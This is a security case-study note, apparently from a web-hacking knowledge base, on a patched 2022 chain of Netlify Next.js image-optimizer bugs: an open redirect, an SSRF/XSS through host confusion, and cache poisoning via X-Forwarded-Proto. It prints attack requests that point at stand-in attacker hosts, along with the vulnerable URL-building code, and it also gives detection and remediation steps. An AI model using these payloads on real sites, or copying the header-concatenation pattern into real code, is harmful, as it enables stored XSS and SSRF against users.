# Netlify Next.js Image Optimizer Chain

Sam Curry and Shubham Shah's 2022 research chains three independent bugs in Netlify's Next.js image-optimization stack — an open redirect, a URL-parser host-confusion SSRF/XSS, and an unkeyed-header SSRF that became stored, cached XSS — into a single case study of why web3 front-ends need integrity more than confidentiality.

> [!info] Worked case study
> Part of the **[[HTTP-Desync-and-Caching/Readme|HTTP Desync & Caching Attacks]]** module. This note is a specific, dated chain against one now-patched stack — read [[Web-Cache-Poisoning]] first for the general unkeyed-input methodology this chain is an instance of.

---

## Overview

Sam Curry's *Exploiting Web3's Hidden Attack Surface: Universal XSS on Netlify's Next.js Library* (published 21 September 2022, reported 24 August 2022, fixed 26 August 2022) documents why the usual confidentiality/integrity/availability priority ordering inverts for many decentralised-application front-ends. Most "web3" reads and writes go straight to a public blockchain, so leaking chain data buys an attacker little. What matters is **integrity**: a front-end that renders a token logo, a contract address, or an approval prompt from an attacker-controlled source can trick a user into signing a malicious transaction, and the ecosystem has no equivalent of a TLS lock icon for "this contract really belongs to this site." Curry frames the whole write-up around that inversion, then shows three ways Netlify's Next.js integration lets an attacker control what gets rendered.

The common thread across all three findings is the same one that runs through this whole module: a value the application trusts (a query parameter, a forwarded-proto header) gets concatenated into a URL or file fetch without the validation the trust implies.

Netlify's own advisory for this class of bug is **GHSA-9jjv-524m-jm98**; sites named as affected at disclosure time include Gemini, PancakeSwap, Docusign, Moonpay and Celo, chosen because Next.js on Netlify/Vercel/GitHub Pages is the default stack for wallet-extension integrations (Phantom, MetaMask, Coinbase Wallet).

---

## Finding 1 — open redirect in `/_next/image`

Next.js's built-in image-optimization route fetches a "local" resource by issuing a mock internal request. Because the target comes from a GET parameter rather than a real request line, an attacker can smuggle characters — backslashes — that would never survive unencoded in a genuine HTTP request line.

```http
GET /_next/image?url=//example.com/&q=100&w=128&h=128 HTTP/1.1
Host: victim.example
```

The handler treats `//example.com/` as a protocol-relative path, and because the resolved folder does not exist, Next.js's default 404-to-redirect behaviour returns:

```http
HTTP/1.1 308 Permanent Redirect
Location: /\/\/example.com
```

The redirect is handed straight to the browser rather than followed server-side — the backend already errored on the doubled-slash route, so it bounces the client instead. Every site running the default `next/image` component is affected. Impact is highest where the domain sits on an OAuth `redirect_uri` allowlist: an open redirect there is a direct route to [[OAuth-Redirect-URI-Attacks|account takeover]].

---

## Finding 2 — host confusion in `@netlify/ipx`

Netlify's image proxy — one of several forks of the `unjs/ipx` project, alongside Nuxt's own (Nuxt's variant refuses to fetch remote URLs; Netlify's does not) — exposes a route under `/_ipx/`. Normal usage looks like:

```text
/_ipx/w_200/%2flocal.png                                    (local file)
/_ipx/w_200/https:%2f%2fallowed-site.com%2fimage.png         (whitelisted remote host)
```

The `unjs/ufo` URL parser backing the route can be confused with an embedded backslash-at sequence:

```http
GET /_ipx/w_200/https:%2f%2fexample.com%5c@attacker.com%2fattack.svg HTTP/1.1
Host: victim.example
```

`ufo` treats `example.com` (the allowlisted host, before the `\@`) as satisfying the host check, but the actual fetch resolves against `attacker.com` — a URL-parser userinfo-confusion bug of the same shape [[SSRF-Filter-Bypass]] catalogues for server-side fetch validation generally. Serving an `.svg` with `image/svg+xml` from the attacker host executes script in the victim origin's response, and the same bypass lets an attacker read images from arbitrary hosts through the allowlisted proxy. Reach is wide because the `_ipx` route ships enabled by default on many Netlify deployments.

---

## Finding 3 — full chain via `x-forwarded-proto`

The most severe finding is in `netlify-ipx/index.ts`. The handler builds the fetch target for **local** images like this (paraphrased from the disclosed source):

```ts
const host = event.headers.host
const protocol = event.headers['x-forwarded-proto'] || 'http'
const isLocal = !id.startsWith('http')
if (isLocal) {
  id = `${protocol}://${host}${id.startsWith('/') ? '' : '/'}${id}`
}
// ... passed straight in:
loadSourceImage({ cacheDir, url: id, ... })
```

`x-forwarded-proto` is meant to carry `http` or `https`. Nothing stops it carrying an entire alternate origin, and because the header value is concatenated directly ahead of `host`, a value ending in `?` or `#` comments out everything the application meant to append:

```http
GET /_ipx/example.svg HTTP/1.1
Host: victim.example
X-Forwarded-Proto: http://attacker.example/malicious.svg?
```

No host-allowlist check applies here — this is the *local*-image branch, which the first two findings' allowlist logic never reaches. The resulting URL is `http://attacker.example/malicious.svg?://victim.example/example.svg`, which `loadSourceImage` fetches verbatim, following `?` as the start of a (empty) query string on the attacker's URL. Because the optimizer's caching layer keys on the requested path (`/_ipx/example.svg`) and not on the header that decided its content, the poisoned response is stored:

1. Attacker sends the request above once.
2. The server proxies to `attacker.example`, returns the malicious SVG, and caches it under `/_ipx/example.svg`.
3. Any later visitor requesting `/_ipx/example.svg` with no special headers is served the cached attacker content — stored XSS at an attacker-chosen path under `/_ipx/`.

This is textbook [[Web-Cache-Poisoning|web cache poisoning]] via an unkeyed header, with a full-response [[Server-Side-Request-Forgery|SSRF]] riding along: `netlify-ipx` forwards `event.headers.cookie` as `requestHeaders.cookie` on the outbound fetch, so the attacker's response handler also receives whatever cookies the caching layer's own request carries.

---

## Reproducing this safely

> [!warning] This exact chain is patched
> Netlify fixed all three findings on 26 August 2022 (advisory GHSA-9jjv-524m-jm98). There is no live target to practise the exact payloads above — the value of this note is the *pattern*: header-controlled URL construction reaching an unkeyed cache. Look for the same shape (a forwarded-proto, forwarded-host, or similar header concatenated into a fetch URL with no `?`/`#` sanitisation) in the [[Web-Cache-Poisoning]] cache-buster methodology, and test any Next.js/Netlify `_ipx` or `_next/image` route you encounter for the allowlist-bypass and open-redirect shapes shown here, using your own cache-buster query string so you never poison a real entry.

---

## Impact

| Finding | Primitive | Requires | Typical severity |
| --- | --- | --- | --- |
| `/_next/image` open redirect | Client bounced to attacker origin | Default `next/image` config | Medium → High (Critical if on an OAuth allowlist) |
| `@netlify/ipx` host confusion | SSRF + stored XSS via SVG | Default `_ipx` route enabled | High → Critical |
| `x-forwarded-proto` chain | Unauthenticated stored XSS, SSRF with cookie forwarding, cache poisoning | Local-image branch, no allowlist check reached | Critical |

---

## Detection

- Fingerprint the stack: `X-Powered-By`, `/_next/`, `/_ipx/` routes, and Netlify-specific response headers indicate this class applies.
- Test `/_next/image?url=` for doubled-slash and backslash confusion producing an unexpected `Location`.
- Test every header the application might read into a URL builder (`X-Forwarded-Proto`, `X-Forwarded-Host`, `Origin`) against `_ipx`/`_next/image` routes specifically — not just the page-level unkeyed-header sweep covered in [[Web-Cache-Poisoning]], because image-optimizer routes are frequently exempted from a site's general WAF and cache-key rules.
- Confirm cache persistence exactly as in [[Web-Cache-Poisoning]]: send the busted payload twice and watch for a stored `hit` on the second request.

## Remediation

- **Never concatenate a client header into a URL passed to an outbound fetch.** Validate `x-forwarded-proto` against an enum of `http`/`https` only, and derive the canonical host from server configuration, not from `Host`.
- **Apply the remote-host allowlist on every branch**, including the "local" path — the bug here existed specifically because the local branch was assumed safe and therefore unchecked.
- **Reject `?` and `#` in header values used for URL construction**, or use a URL-building library that treats the header as an opaque path segment rather than concatenating raw strings.
- **Key the image-optimizer cache on every input that influences the fetch**, including any forwarded-proto/host header the handler reads — or better, strip those headers at the edge before they reach the optimizer.

---

## References

- [Sam Curry — Exploiting Web3's Hidden Attack Surface: Universal XSS on Netlify's Next.js Library](https://samcurry.net/universal-xss-on-netlifys-next-js-library/) (2022) — primary source for all three findings
- [GitHub Security Advisory GHSA-9jjv-524m-jm98](https://github.com/advisories/GHSA-9jjv-524m-jm98) — Netlify's advisory for the `@netlify/ipx` issue, as cited by the primary source
- [PortSwigger — Top 10 web hacking techniques of 2022](https://portswigger.net/research/top-10-web-hacking-techniques-of-2022) — ranked this research #10
- [RFC 9111 — HTTP Caching](https://www.rfc-editor.org/rfc/rfc9111)
- [CWE-444 — Inconsistent Interpretation of HTTP Requests](https://cwe.mitre.org/data/definitions/444.html)

## Related

- [[Web-Cache-Poisoning]] — the general unkeyed-input methodology this chain instantiates.
- [[HTTP-Request-Smuggling]] — the sibling desync family sharing the "trusted input reaches an untrusted sink" root cause.
- [[Server-Side-Request-Forgery]] — the SSRF half of Finding 3's impact.
- [[Cross-Site-Scripting(XSS)]] — the stored-XSS payload delivered once the SVG is cached.
- [[OAuth-Redirect-URI-Attacks]] — the escalation path for Finding 1 when the redirect target sits on an OAuth allowlist.
- [[HTTP-Desync-and-Caching/Readme|HTTP Desync & Caching Attacks]] — module hub.
